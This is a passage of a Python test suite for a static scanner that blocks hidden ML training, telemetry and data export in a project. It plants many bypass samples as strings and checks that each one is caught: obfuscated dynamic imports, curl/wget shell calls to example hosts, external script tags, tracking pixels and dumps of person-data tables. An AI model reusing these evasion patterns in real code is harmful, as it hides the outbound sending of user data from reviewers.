        from packages.spine.notify import wire_transport
        from packages.spine.proof import tsa

        self.assertEqual(wire_transport.LOOPBACK, "127.0.0.1")
        self.assertEqual(
            tsa.AUTHORITIES,
            (
                ("digicert", "http://timestamp.digicert.com"),
                ("sectigo", "https://timestamp.sectigo.com"),
            ),
        )
        alert_port_path = REPO / "packages" / "spine" / "operations" / "alert_port.py"
        findings = _audit_alert_port_source(alert_port_path.read_text(encoding="utf-8"))
        self.assertEqual(findings, [], "\n".join(findings))

    def test_invariant_c_declared_and_locked_dependencies_contain_zero_ml_or_telemetry(self):
        pyproject = REPO / "packages" / "spine" / "pyproject.toml"
        reqs = REPO / "road" / "requirements.txt"
        dockerfile = REPO / "Dockerfile"
        pkg_json = REPO / "web" / "package.json"
        pkg_lock = REPO / "web" / "package-lock.json"

        for required in (pyproject, reqs, dockerfile, pkg_json, pkg_lock):
            self.assertTrue(required.is_file(), f"missing required manifest {required}")

        findings = (
            scan_pyproject_toml(pyproject.read_text(encoding="utf-8"))
            + scan_requirements_txt(reqs.read_text(encoding="utf-8"))
            + scan_dockerfile_pip(dockerfile.read_text(encoding="utf-8"))
            + scan_package_json(pkg_json.read_text(encoding="utf-8"))
            + scan_package_lock_json(pkg_lock.read_text(encoding="utf-8"))
        )
        self.assertEqual(
            findings, [],
            "declared or locked dependencies must contain zero ML training, "
            "fine-tuning, experiment-tracking, or model-telemetry packages:\n"
            + "\n".join(findings),
        )


# ── Kill-Table / Mutation Self-Tests ─────────────────────────────────────────

class NoSilentModelTrainingSelfTest(unittest.TestCase):
    """Proves every single guard fails CLOSED on planted violations and stays
    quiet on lawful inference controls."""

    def _scan_py(self, code: str, relpath: str = "packages/spine/understand/synthetic.py") -> list[str]:
        return scan_python_source(
            code,
            relpath,
            allowed_top_level=ALLOWED_PACKAGES_TOPLEVEL_IMPORTS,
            allowed_sensitive=ALLOWED_PACKAGES_SENSITIVE_IMPORTS,
            allowed_outbound=ALLOWED_SPINE_OUTBOUND_MODULES,
            check_dataset_exports=True,
            enforce_model_call_seams=True,
            fail_on_unresolvable_dynamic_import=True,
            forbid_test_imports=True,
        )

    def test_kill_p0_1_model_call_and_factory_seam_bypasses(self):
        cases = {
            "module import understand.client": (
                "packages/spine/worker.py",
                "import packages.spine.understand.client as c\n"
                "def f():\n    return c.stream_call()\n",
            ),
            "relative import stream_call in understand": (
                "packages/spine/understand/pipeline.py",
                "from .client import stream_call\n",
            ),
            "relative module import client in understand": (
                "packages/spine/understand/runs.py",
                "from . import client as c\n"
                "def f():\n    return c.stream_call()\n",
            ),
            "relative import provider factory": (
                "packages/spine/understand/pipeline.py",
                "from .provider import make_openai_compat_call\n",
            ),
            "module attr make_anthropic_call": (
                "packages/spine/worker.py",
                "import packages.spine.understand.provider as p\n"
                "def f():\n    return p.make_anthropic_call()\n",
            ),
            "getattr stream_call": (
                "packages/spine/worker.py",
                "def f(mod):\n    return getattr(mod, 'stream_call')()\n",
            ),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src, relpath=relpath)
                self.assertTrue(hits, f"P0-1 bypass not caught: {label}")

    def test_kill_p0_2_dynamic_import_and_exec_bypasses(self):
        cases = {
            "import_module kwarg name=": "import importlib\nimportlib.import_module(name='torch')\n",
            "import_module kwarg unresolvable": "import importlib\ndef f(x):\n    return importlib.import_module(name=x)\n",
            "from builtins import __import__": "from builtins import __import__ as imp\nimp('torch')\n",
            "aliased importlib.util find_spec": "import importlib.util as iu\niu.find_spec('torch')\n",
            "spec_from_file_location": "import importlib.util as iu\niu.spec_from_file_location('x', 'x.py')\n",
            "importlib.machinery": "import importlib.machinery\n",
            "pkgutil resolve_name": "import pkgutil\npkgutil.resolve_name('torch:nn')\n",
            "runpy run_module": "import runpy\nrunpy.run_module('torch')\n",
            "exec call": "exec('import torch')\n",
            "eval call": "eval('__import__(\"torch\")')\n",
            "rebinding importlib.import_module": "import importlib\nfn = importlib.import_module\nfn('torch')\n",
            "getattr builtins __import__": "import builtins\ng = getattr(builtins, '__import__')\n",
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src)
                self.assertTrue(hits, f"P0-2 bypass not caught: {label}")

    def test_kill_p0_3_and_p1_4_frontend_comment_regex_jsx_and_egress_bypasses(self):
        cases = {
            "regex literal /[/*]/ before banned import": (
                "const r = /[/*]/\nimport posthog from 'posthog-js'\n"
            ),
            "regex literal /https?:\\/\\// before banned host": (
                "const re = /https?:\\/\\//\nfetch('https://api.openai.com/v1/fine_tuning/jobs')\n"
            ),
            "JSX apostrophe don't before banned import": (
                "export const A = () => <p>We don't store data</p>\n"
                "import { Langfuse } from 'langfuse'\n"
            ),
            "unterminated block comment": (
                "/* unterminated comment\nexport const x = 1\n"
            ),
            "backtick dynamic import": (
                "const m = await import(`posthog-js`)\n"
            ),
            "mixed-quote concat import": (
                "const m = require('posthog' + \"-js\")\n"
            ),
            "mixed-quote concat endpoint": (
                "fetch('/v1/' + \"fine_tuning/jobs\")\n"
            ),
            "navigator.sendBeacon": (
                "navigator.sendBeacon('/api/x', 'data')\n"
            ),
            "XMLHttpRequest": (
                "const xhr = new XMLHttpRequest()\n"
            ),
            "WebSocket": (
                "const ws = new WebSocket('/ws')\n"
            ),
            "external https URL in browser fetch": (
                "fetch('https://collector.example.edu/ingest', { method: 'POST' })\n"
            ),
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = scan_js_source(src, "web/src/Bypass.tsx")
                self.assertTrue(hits, f"P0-3/P1-4 frontend bypass not caught: {label}")

        bad_html = '<html><head><script src="https://cdn.example.edu/analytics.js"></script></head></html>'
        self.assertTrue(scan_index_html(bad_html))
        bad_proto_rel = '<html><body><script src="//cdn.example.edu/sdk.js"></script></body></html>'
        self.assertTrue(scan_index_html(bad_proto_rel))

    def test_kill_p0_4_stdlib_network_asyncio_and_shell_http_bypasses(self):
        cases = {
            "xmlrpc.client": ("packages/spine/worker.py", "import xmlrpc.client\n"),
            "pycurl": ("packages/spine/worker.py", "import pycurl\n"),
            "httplib2": ("packages/spine/worker.py", "import httplib2\n"),
            "asyncio.open_connection": (
                "packages/spine/worker.py",
                "import asyncio\nasync def f():\n    return await asyncio.open_connection('example.edu', 443)\n",
            ),
            "loop.create_connection": (
                "packages/spine/worker.py",
                "async def f(loop):\n    return await loop.create_connection(object, 'example.edu', 443)\n",
            ),
            "from os import system": ("packages/spine/worker.py", "from os import system\nsystem('curl https://example.edu')\n"),
            "from os import popen": ("packages/spine/worker.py", "from os import popen\npopen('wget https://example.edu')\n"),
            "subprocess args= kwarg": ("packages/spine/worker.py", "import subprocess\nsubprocess.run(args=['curl', 'https://example.edu'])\n"),
            "sh -c curl": ("packages/spine/worker.py", "import subprocess\nsubprocess.run(['sh', '-c', 'curl https://example.edu'])\n"),
            "env prefix FOO=1 curl": ("packages/spine/worker.py", "import subprocess\nsubprocess.run('FOO=1 curl https://example.edu', shell=True)\n"),
        }
        for label, (relpath, src) in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src, relpath=relpath)
                self.assertTrue(hits, f"P0-4 bypass not caught: {label}")

    def test_kill_p1_3_manifest_and_lockfile_bypasses(self):
        bad_dep_group = (
            '[project]\nname = "libration-spine"\nversion = "0.1.0"\ndependencies = []\n'
            '[dependency-groups]\ndev = ["langchain-core==0.3.0"]\n'
        )
        self.assertTrue(scan_pyproject_toml(bad_dep_group))

        bad_build_sys = (
            '[build-system]\nrequires = ["setuptools", "pytorch==2.0.0"]\n'
            '[project]\nname = "libration-spine"\nversion = "0.1.0"\ndependencies = []\n'
        )
        self.assertTrue(scan_pyproject_toml(bad_build_sys))
        self.assertTrue(scan_dockerfile_pip('RUN pip3 --no-cache-dir install "botocore==1.35.0"\n'))
        self.assertTrue(scan_dockerfile_pip('RUN pip install -r extra-reqs.txt\n'))
        self.assertTrue(scan_requirements_txt("-r other.txt\n"))
        self.assertTrue(scan_requirements_txt("git+https://example.edu/org/ml-pkg.git\n"))
        self.assertTrue(scan_requirements_txt("sentry-sdk==2.0.0\n"))
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "dependencies": {"harmless-name": "npm:posthog-js@^1.0.0"},
        })))
        self.assertTrue(scan_package_lock_json(json.dumps({
            "packages": {"node_modules/harmless-name": {"name": "langfuse", "version": "3.0.0"}},
        })))

    def test_kill_p1_5_multivalue_env_list_zip_attr_urljoin_and_person_writes(self):
        cases = {
            "variable later overwritten with benign value": (
                "def bad():\n    k = 'store'\n    return {k: True}\n"
                "def benign():\n    k = 'model'\n    return {k: 'm'}\n"
            ),
            "2-element list inside dict()": "BODY = dict([['store', True]])\n",
            "dict(zip(...)) store True": "BODY = dict(zip(['model', 'store'], ['m', True]))\n",
            "attribute assignment .store = True": "def f(req):\n    req.store = True\n",
            "urljoin relative fine_tuning/jobs": (
                "from urllib.parse import urljoin\n"
                "U = urljoin('https://example.edu/', 'v1/fine_tuning/jobs')\n"
            ),
            "str.replace endpoint obfuscation": "P = '/v1/XXXX/jobs'.replace('XXXX', 'fine_tuning')\n",
            "compressed jsonl.gz extension": "OUT = 'export_reports.jsonl.gz'\n",
            "compressed parquet.zst extension": "OUT = 'export_prose.parquet.zst'\n",
            "person-data table with open(..., 'w')": (
                "def dump(cur, tid):\n"
                "    cur.execute('SELECT content_text FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with open('out.dat', 'w') as fh:\n        fh.write(str(cur.fetchall()))\n"
            ),
            "person-data table with Path.write_text": (
                "import pathlib\n"
                "def dump(cur, tid):\n"
                "    cur.execute('SELECT prose FROM spine.ai_prose WHERE tenant_id = %s', (tid,))\n"
                "    pathlib.Path('out.dat').write_text(str(cur.fetchall()))\n"
            ),
            "person-data table with SQL COPY TO": (
                "def dump(cur, tid):\n"
                "    cur.execute('COPY (SELECT content_text FROM spine.reports WHERE tenant_id = %s) TO STDOUT', (tid,))\n"
            ),
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src, relpath="packages/spine/export_bypass.py")
                self.assertTrue(hits, f"P1-5 bypass not caught: {label}")

    def test_kill_banned_ml_and_telemetry_imports_all_forms(self):
        cases = {
            "direct torch": "import torch\n",
            "aliased torch": "import torch as t\n",
            "from peft import LoraConfig": "from peft import LoraConfig\n",
            "from transformers": "from transformers import AutoModelForCausalLM\n",
            "local import wandb": "def f():\n    import wandb\n    return wandb\n",
            "local import mlflow": "def f():\n    import mlflow as m\n",
            "from langsmith": "from langsmith import traceable\n",
            "importlib.import_module torch": "import importlib\nm = importlib.import_module('torch')\n",
            "aliased importlib": "import importlib as il\nm = il.import_module('transformers')\n",
            "from importlib import_module": "from importlib import import_module as im\nim('peft')\n",
            "builtin __import__ concat": "m = __import__('wan' + 'db')\n",
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src)
                self.assertTrue(hits, f"guard FAILED TO CATCH planted violation: {label}")

    def test_kill_provider_fine_tuning_endpoints_and_sdk_calls(self):
        cases = {
            "openai fine_tuning literal": "PATH = '/v1/fine_tuning/jobs'\n",
            "openai files literal": "PATH = '/v1/files'\n",
            "openai batches literal": "PATH = '/v1/batches'\n",
            "anthropic messages batches": "PATH = '/v1/messages/batches'\n",
            "gemini tunedModels literal": "URL = 'https://example.edu/v1beta/tunedModels'\n",
            "sdk fine_tuning.jobs.create": "def f(client):\n    return client.fine_tuning.jobs.create(model='m')\n",
            "sdk files.create purpose fine-tune": "def f(client, fh):\n    return client.files.create(file=fh, purpose='fine-tune')\n",
            "dict purpose fine-tune": "BODY = {'purpose': 'fine-tune', 'file': 'x'}\n",
            "string concat endpoint": "PATH = '/v1/' + 'fine_tuning/jobs'\n",
            "f-string endpoint": "def f(base):\n    return f'{base}/v1/fine_tuning/jobs'\n",
            "var-indirected concat": "P = '/v1/'\nQ = P + 'files'\n",
            "getattr fine_tuning": "def f(c):\n    return getattr(c, 'fine_tuning')\n",
            "createTunedModel call": "def f(svc):\n    return svc.createTunedModel(base='m')\n",
            "def train_model": "def train_model(rows):\n    return rows\n",
            "def run_rlhf": "def run_rlhf(rows):\n    return rows\n",
            "def apply_lora": "def apply_lora(weights):\n    return weights\n",
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src)
                self.assertTrue(hits, f"guard FAILED TO CATCH planted violation: {label}")

    def test_kill_opt_in_storage_training_flags_and_headers(self):
        cases = {
            "dict store True": "BODY = {'model': 'm', 'store': True}\n",
            "dict store string true": "BODY = {'model': 'm', 'store': 'true'}\n",
            "dict store dynamic var": "def f(flag):\n    return {'model': 'm', 'store': flag}\n",
            "kwarg store True": "def f(send):\n    return send(model='m', store=True)\n",
            "subscript store True": "def f(body):\n    body['store'] = True\n",
            "setdefault store True": "def f(body):\n    body.setdefault('store', True)\n",
            "dict allow_training True": "BODY = {'allow_training': True}\n",
            "kwarg train_on_data True": "def f(send):\n    return send(train_on_data=True)\n",
            "dict training_file": "BODY = {'training_file': 'file-123'}\n",
            "dict validation_file": "BODY = {'validation_file': 'file-456'}\n",
            "header X-OpenAI-Data-Sharing": "HEADERS = {'X-OpenAI-Data-Sharing': 'true'}\n",
            "header x-stainless-store": "HEADERS = {'x-stainless-store': 'true'}\n",
            "header subscript assignment": "def f(h):\n    h['X-Allow-Training'] = '1'\n",
            "header tuple": "HDRS = [('X-OpenAI-Data-Sharing', 'true')]\n",
            "dict tuple store True": "BODY = dict([('store', True)])\n",
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src)
                self.assertTrue(hits, f"guard FAILED TO CATCH planted violation: {label}")

    def test_kill_person_data_dataset_exports(self):
        cases = {
            "reports to jsonl": (
                "def dump(cur, tid):\n"
                "    cur.execute('SELECT content_text FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with open('train_reports.jsonl', 'w') as fh:\n        fh.write(str(cur.fetchall()))\n"
            ),
            "ai_prose to parquet": (
                "def dump(cur, tid, table):\n"
                "    cur.execute('SELECT prose FROM spine.ai_prose WHERE tenant_id = %s', (tid,))\n"
                "    table.to_parquet('prose_dataset.parquet')\n"
            ),
            "member_contacts write_parquet": (
                "def dump(cur, tid, pq, tbl):\n"
                "    cur.execute('SELECT * FROM spine.member_contacts WHERE tenant_id = %s', (tid,))\n"
                "    pq.write_parquet(tbl, 'contacts.parquet')\n"
            ),
            "Dataset.from_dict on memberships": (
                "def dump(cur, tid, Dataset):\n"
                "    cur.execute('SELECT * FROM spine.memberships WHERE tenant_id = %s', (tid,))\n"
                "    return Dataset.from_dict({'rows': cur.fetchall()})\n"
            ),
            "csv.DictWriter on record_requests": (
                "import csv\n"
                "def dump(cur, tid, fh):\n"
                "    cur.execute('SELECT * FROM spine.record_requests WHERE tenant_id = %s', (tid,))\n"
                "    w = csv.DictWriter(fh, fieldnames=['id'])\n    w.writeheader()\n"
            ),
        }
        for label, src in cases.items():
            with self.subTest(case=label):
                hits = self._scan_py(src, relpath="packages/spine/export_train.py")
                self.assertTrue(hits, f"guard FAILED TO CATCH planted dataset export: {label}")

    def test_positive_controls_lawful_inference_and_manifests_stay_clean(self):
        lawful_py = (
            '"""Explorable docstring mentioning no real endpoints."""\n'
            "import json\n"
            "PATH = '/v1/messages'\n"
            "def build_payload(model: str, user_text: str) -> dict:\n"
            "    return {\n"
            "        'model': model,\n"
            "        'max_tokens': 256,\n"
            "        'stream': True,\n"
            "        'store': False,\n"
            "        'messages': [{'role': 'user', 'content': user_text}],\n"
            "    }\n"
        )
        self.assertEqual(self._scan_py(lawful_py), [])

        lawful_app_parse = (
            "from urllib.request import parse_http_list\n"
            "def headers(h: str) -> list[str]:\n    return parse_http_list(h)\n"
        )
        self.assertEqual(self._scan_py(lawful_app_parse, relpath="packages/spine/api/app.py"), [])

        lawful_ts = (
            "// Standalone comment mentioning /v1/fine_tuning or posthog-js\n"
            "import { useState } from 'react'\n"
            "export const Note = () => <p>We don't share your data</p>\n"
            "export async function submit(body: unknown) {\n"
            "  return fetch('/api/reports', { method: 'POST', body: JSON.stringify(body) })\n"
            "}\n"
        )
        self.assertEqual(scan_js_source(lawful_ts, "web/src/Lawful.tsx"), [])

        lawful_html = '<!doctype html><html><body><script type="module" src="/src/main.tsx"></script></body></html>'
        self.assertEqual(scan_index_html(lawful_html), [])

        lawful_pyproject = (
            '[project]\nname = "libration-spine"\nversion = "0.1.0"\n'
            'dependencies = ["psycopg[binary]==3.3.4", "fastapi==0.141.1"]\n'
        )
        self.assertEqual(scan_pyproject_toml(lawful_pyproject), [])

        lawful_pkg_json = json.dumps({
            "name": "libration-member-web",
            "dependencies": {"react": "^19.2.0"},
        })
        self.assertEqual(scan_package_json(lawful_pkg_json), [])

    def test_end_to_end_synthetic_tree_walker_catches_planted_file(self):
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            planted_py = root / "packages" / "spine" / "understand" / "sneaky_train.py"
            planted_py.parent.mkdir(parents=True, exist_ok=True)
            planted_py.write_text(
                "import torch as t\nENDPOINT = '/v1/' + 'fine_tuning/jobs'\n",
                encoding="utf-8",
            )
            hits = scan_spine_tree(root)
            self.assertTrue(any("sneaky_train.py" in h and "torch" in h for h in hits), f"got {hits}")
            self.assertTrue(any("sneaky_train.py" in h and "fine-tuning endpoint" in h for h in hits), f"got {hits}")

            planted_ts = root / "web" / "src" / "Sneaky.tsx"
            planted_ts.parent.mkdir(parents=True, exist_ok=True)
            planted_ts.write_text("import posthog from 'posthog-js'\nexport const x = posthog\n", encoding="utf-8")
            js_hits = scan_web_tree(root)
            self.assertTrue(any("Sneaky.tsx" in h and "posthog-js" in h for h in js_hits), f"got {js_hits}")

            planted_eval = root / "evals" / "sneaky_eval.py"
            planted_eval.parent.mkdir(parents=True, exist_ok=True)
            planted_eval.write_text(
                "import importlib.util as iu\niu.spec_from_file_location('other', 'other.py')\nOUT = 'dump.jsonl'\n",
                encoding="utf-8",
            )
            eval_hits = scan_evals_tree(root)
            self.assertTrue(any("spec_from_file_location" in h for h in eval_hits), f"got {eval_hits}")
            self.assertTrue(any(".jsonl" in h for h in eval_hits), f"got {eval_hits}")

            nested_keys = [k for _p, k, _v in _walk_json_keys({"a": [{"extra": {"store": True}}]})]
            self.assertIn("store", nested_keys)

    def test_kill_r2_leading_star_export_from_inline_script_pip_flags_and_subscript(self):
        leading_star_js = (
            "const x = 1\n"
            "  * fetch('https://api.openai.com/v1/fine_tuning/jobs')\n"
        )
        self.assertTrue(scan_js_source(leading_star_js, "web/src/Star.tsx"))

        lawful_jsx_comment = (
            "export const C = () => (\n"
            "  <div>\n"
            "    {/* benign note mentioning /v1/fine_tuning */}\n"
            "    <p>Hello</p>\n"
            "  </div>\n"
            ")\n"
        )
        self.assertEqual(scan_js_source(lawful_jsx_comment, "web/src/Ok.tsx"), [])
        self.assertTrue(scan_js_source("{/* unterminated jsx\n<div/>\n", "web/src/BadJsx.tsx"))

        self.assertTrue(scan_js_source('export * from "posthog-js"\n', "web/src/Reexport.ts"))
        self.assertTrue(scan_js_source('export { Langfuse } from "langfuse"\n', "web/src/Reexport2.ts"))
        inline_script_html = (
            "<html><body><script>fetch('https://collector.example.edu/v1/fine_tuning/jobs')</script></body></html>"
        )
        self.assertTrue(scan_index_html(inline_script_html))

        self.assertTrue(scan_requirements_txt("-rtrain.txt\n"))
        self.assertTrue(scan_requirements_txt("-cfoo.txt\n"))
        self.assertTrue(scan_dockerfile_pip("RUN pip install -rtrain.txt\n"))
        self.assertTrue(scan_dockerfile_pip("RUN pip install -e.\n"))
        self.assertEqual(scan_requirements_txt("--require-hashes\nfastapi==0.141.1\n"), [])

        self.assertTrue(self._scan_py('import builtins\nbuiltins.__dict__["__import__"]("torch")\n'))
        self.assertTrue(self._scan_py("from packages.spine.understand.client import *\n", relpath="packages/spine/worker.py"))
        self.assertTrue(self._scan_py("from packages.spine.understand.provider import *\n", relpath="packages/spine/worker.py"))
        self.assertTrue(self._scan_py("import importlib\ndef f(m):\n    return importlib.reload(m)\n"))


class NoSilentModelTrainingSideKickR1Test(unittest.TestCase):
    """Regression kill-table for every Side-Kick Round-1 finding (5 P0 + 1 P1)."""

    def _scan_py(self, code: str, relpath: str = "packages/spine/understand/synthetic.py") -> list[str]:
        return scan_python_source(
            code,
            relpath,
            allowed_top_level=ALLOWED_PACKAGES_TOPLEVEL_IMPORTS,
            allowed_sensitive=ALLOWED_PACKAGES_SENSITIVE_IMPORTS,
            allowed_outbound=ALLOWED_SPINE_OUTBOUND_MODULES,
            check_dataset_exports=True,
            enforce_model_call_seams=True,
            fail_on_unresolvable_dynamic_import=True,
            forbid_test_imports=True,
        )

    def test_kill_r1_p0_1_ts_ast_and_html_parser_bypasses(self):
        js_cases = {
            "template literal /* ... */ blinding": (
                "const a = `/*`\n"
                "import posthog from 'posthog-js'\n"
                "fetch('https://api.openai.com/v1/fine_tuning/jobs', { body: JSON.stringify({ store: true, allow_training: true }) })\n"
                "const b = `*/`\n"
            ),
            "inline comment in import from": "import posthog from /* ok */ 'posthog-js'\n",
            "inline comment in dynamic import": "const m = import(/* ok */ 'langfuse')\n",
            "inline comment in require": "const m = require(/* ok */ 'openai')\n",
            "protocol-relative fetch": "fetch('//collector.example.edu/ingest')\n",
            "multiline string concat URL": (
                "const u = 'https:/'\n"
                "  + '/api.open'\n"
                "  + 'ai.com/v1/fine_tuning/jobs'\n"
            ),
            "template literal protocol interpolation": "const p = 'https'; fetch(`${p}://collector.example.edu/ingest`)\n",
            "new Image().src": "const i = new Image(); i.src = '/api/leak'\n",
            "new EventSource": "const es = new EventSource('/api/stream')\n",
            "bracket window['WebSocket']": "const W = window['WebSocket']\n",
            "multiline store true": "const body = {\n  store:\n    true,\n}\n",
        }
        for label, src in js_cases.items():
            with self.subTest(js_case=label):
                self.assertTrue(scan_js_source(src, "web/src/R1Bypass.tsx"), f"P0-1 JS bypass missed: {label}")

        html_cases = {
            "unquoted script src": "<html><body><script src=https://cdn.example.edu/a.js></script></body></html>",
            "protocol-relative unquoted script src": "<html><body><script src=//cdn.example.edu/a.js></script></body></html>",
            "HTML entity encoded script src": '<html><body><script src="&#104;ttps://cdn.example.edu/a.js"></script></body></html>',
            "whitespace before > in closing script": "<html><body><script>fetch('https://collector.example.edu/x')</script ></body></html>",
            "> inside attribute before src": '<html><body><script data-x=">" src="//cdn.example.edu/a.js"></script></body></html>',
            "link modulepreload external": '<html><head><link rel="modulepreload" href="https://cdn.example.edu/a.js"></head></html>',
            "img external src": '<html><body><img src="https://collector.example.edu/pixel.gif"></body></html>',
            "iframe external src": '<html><body><iframe src="//collector.example.edu/frame"></iframe></body></html>',
            "inline onload handler": '<html><body onload="fetch(\'/api/x\')"></body></html>',
        }
        for label, html_src in html_cases.items():
            with self.subTest(html_case=label):
                self.assertTrue(scan_index_html(html_src), f"P0-1 HTML bypass missed: {label}")

    def test_kill_r1_p0_2_init_relative_dynamic_egress_and_packages_scope(self):
        self.assertEqual(
            _resolve_relative_module("packages/spine/understand/__init__.py", "client", 1),
            "packages.spine.understand.client",
        )
        self.assertTrue(self._scan_py(
            "from .client import stream_call\n",
            relpath="packages/spine/understand/__init__.py",
        ))
        self.assertTrue(self._scan_py(
            "from .provider import make_openai_compat_call\n",
            relpath="packages/spine/understand/__init__.py",
        ))

        py_cases = {
            "builtins.getattr __import__": "import builtins\nbuiltins.getattr(builtins, '__import__')('torch')\n",
            "vars(builtins).get __import__": "import builtins\nvars(builtins).get('__import__')('torch')\n",
            "operator.attrgetter": "import operator\noperator.attrgetter('__import__')\n",
            "operator.methodcaller": "import operator\noperator.methodcaller('import_module', 'torch')\n",
            "functools.partial import_module": "import functools, importlib\nfunctools.partial(importlib.import_module, 'torch')()\n",
            "walrus rebinding __import__": "import builtins\nif (f := builtins.__import__):\n    f('torch')\n",
            "AnnAssign rebinding exec": "fn: object = exec\n",
            "tuple unpack rebinding": "import importlib\na, b = importlib.import_module, 1\n",
            "from importlib import *": "from importlib import *\n",
            "sliced getattr": "import builtins\ngetattr(builtins, 'xx__import__yy'[2:12])('torch')\n",
            "sys.modules http.client": "import sys\nc = sys.modules['http.client']\n",
            "sys.modules urllib.request": "import sys\nu = sys.modules.get('urllib.request')\n",
            "logging.handlers.HTTPHandler": "import logging.handlers\nh = logging.handlers.HTTPHandler('example.edu', '/x')\n",
            "multiprocessing.connection.Client": "from multiprocessing.connection import Client\n",
            "anyio.connect_tcp": "import anyio\nasync def f():\n    return await anyio.connect_tcp('example.edu', 443)\n",
            "httpcore.request": "import httpcore\nhttpcore.request('POST', 'https://example.edu')\n",
            "os.posix_spawnp": "import os\nos.posix_spawnp('curl', ['curl', 'https://example.edu'], {})\n",
            "asyncio.create_subprocess_shell": "import asyncio\nasync def f():\n    return await asyncio.create_subprocess_shell('curl https://example.edu')\n",
            "subprocess python -c": "import subprocess, sys\nsubprocess.run([sys.executable, '-c', 'import urllib.request'])\n",
            "vars(client).get stream_call": "def f(client):\n    return vars(client).get('stream_call')\n",
            "production import of packages.spine.tests": "from packages.spine.tests import db_util\n",
        }
        for label, src in py_cases.items():
            with self.subTest(py_case=label):
                self.assertTrue(
                    self._scan_py(src, relpath="packages/spine/worker.py"),
                    f"P0-2 Python bypass missed: {label}",
                )

        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "packages" / "spine").mkdir(parents=True)
            (root / "packages" / "spine" / "__init__.py").write_text("", encoding="utf-8")
            sibling = root / "packages" / "ml_trainer" / "train.py"
            sibling.parent.mkdir(parents=True)
            sibling.write_text("import torch\n", encoding="utf-8")
            hits = scan_spine_tree(root)
            self.assertTrue(any("ml_trainer/train.py" in h for h in hits), f"P0-2 sibling package missed: {hits}")

    def test_kill_r1_p0_3_non_model_outbound_seams_oidc_tsa_canary_alert(self):
        self.assertTrue(self._scan_py(
            "from packages.spine.api.oidc import _fetch\n_fetch('https://example.edu')\n",
            relpath="packages/spine/worker.py",
        ))
        self.assertTrue(self._scan_py(
            "from packages.spine.proof.tsa import stamp\n",
            relpath="packages/spine/worker.py",
        ))
        self.assertTrue(self._scan_py(
            "from packages.spine.api import oidc\noidc._fetch('https://example.edu')\n",
            relpath="packages/spine/api/session.py",
        ))
        self.assertTrue(_audit_canary62_source(
            "import urllib.request\n"
            "req = urllib.request.Request('https://api.fireworks.ai/inference/v1/models')\n"
            "req.data = b'secret'\nreq.method = 'POST'\n"
            "urllib.request.urlopen(req)\n"
        ))
        self.assertTrue(_audit_canary62_source(
            "import urllib.request\n"
            "urllib.request.build_opener().open('https://example.edu', data=b'x')\n"
        ))
        self.assertTrue(_audit_canary62_source(
            "from urllib.request import urlopen as uo\n"
            "uo('https://example.edu', data=b'x')\n"
        ))
        self.assertTrue(_audit_alert_port_source(
            "import socket as s\n"
            "def f():\n    return s.socket(2, 1)\n"
        ))

    def test_kill_r1_p0_4_manifest_dockerfile_and_npm_lockfile_bypasses(self):
        self.assertTrue(scan_requirements_txt("tor\\\nch==2.5.0\n"))
        self.assertTrue(scan_requirements_txt("# coding: utf-7\n+AHQ-orch==2.5.0\n"))
        self.assertTrue(scan_requirements_txt("pkg @ file:///local/torch-2.5.0.whl\n"))
        self.assertTrue(scan_requirements_txt("--extra-index-url https://pypi.example.edu/simple\n"))
        self.assertTrue(scan_requirements_txt("--index-url https://pypi.example.edu/simple\n"))
        self.assertTrue(scan_requirements_txt("--find-links ./wheels\n"))
        self.assertTrue(scan_requirements_txt("--require-hashes -r other.txt\n"))

        self.assertTrue(scan_dockerfile_pip('RUN ["pip", "install", "torch==2.5.0"]\n'))
        self.assertTrue(scan_dockerfile_pip('RUN pip --timeout 30 install "torch==2.5.0"\n'))
        self.assertTrue(scan_dockerfile_pip('RUN pip install \\\n  # comment\n  "torch==2.5.0"\n'))
        self.assertTrue(scan_dockerfile_pip('RUN "pip" install torch==2.5.0\n'))
        self.assertTrue(scan_dockerfile_pip('ENV PIP_EXTRA_INDEX_URL=https://pypi.example.edu/simple\n'))
        self.assertTrue(scan_dockerfile_pip('ENV PIP_INDEX_URL=https://pypi.example.edu/simple\n'))
        self.assertTrue(scan_dockerfile_pip('ENV PIP_FIND_LINKS=/wheels\n'))
        self.assertTrue(scan_dockerfile_pip('RUN npm install posthog-js\n'))

        self.assertTrue(scan_pyproject_toml(
            '[project]\nname="x"\nversion="0.1"\ndependencies=["foo @ file:///local/pkg"]\n'
        ))
        self.assertTrue(scan_pyproject_toml(
            '[project]\nname="x"\nversion="0.1"\ndynamic=["dependencies"]\n'
        ))
        self.assertTrue(scan_pyproject_toml(
            '[project]\nname="x"\nversion="0.1"\ndependencies=[]\n'
            '[tool.setuptools.dynamic]\ndependencies={file=["reqs.txt"]}\n'
        ))

        self.assertTrue(scan_package_json(json.dumps({"dependencies": {"x": "https://cdn.example.edu/pkg.tgz"}})))
        self.assertTrue(scan_package_json(json.dumps({"dependencies": {"x": "github:org/repo"}})))
        self.assertTrue(scan_package_json(json.dumps({"dependencies": {"x": "file:../local"}})))
        self.assertTrue(scan_package_json(json.dumps({"overrides": {"posthog-js": "^1.0.0"}})))
        self.assertTrue(scan_package_json(json.dumps({"bundledDependencies": ["langfuse"]})))
        self.assertTrue(scan_package_lock_json(json.dumps({
            "packages": {
                "node_modules/harmless": {
                    "resolved": "https://registry.npmjs.org/posthog-js/-/posthog-js-1.0.0.tgz",
                },
            },
        })))

    def test_kill_r1_p0_5_path_open_sinks_split_tables_and_worker_pin(self):
        cases = {
            "Path.open('w')": (
                "packages/spine/dump.py",
                "import pathlib\ndef f(cur, tid):\n"
                "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n"
                "    with pathlib.Path('out.dat').open('w') as fh:\n        fh.write('x')\n",
            ),
            "from io import open as io_open": (
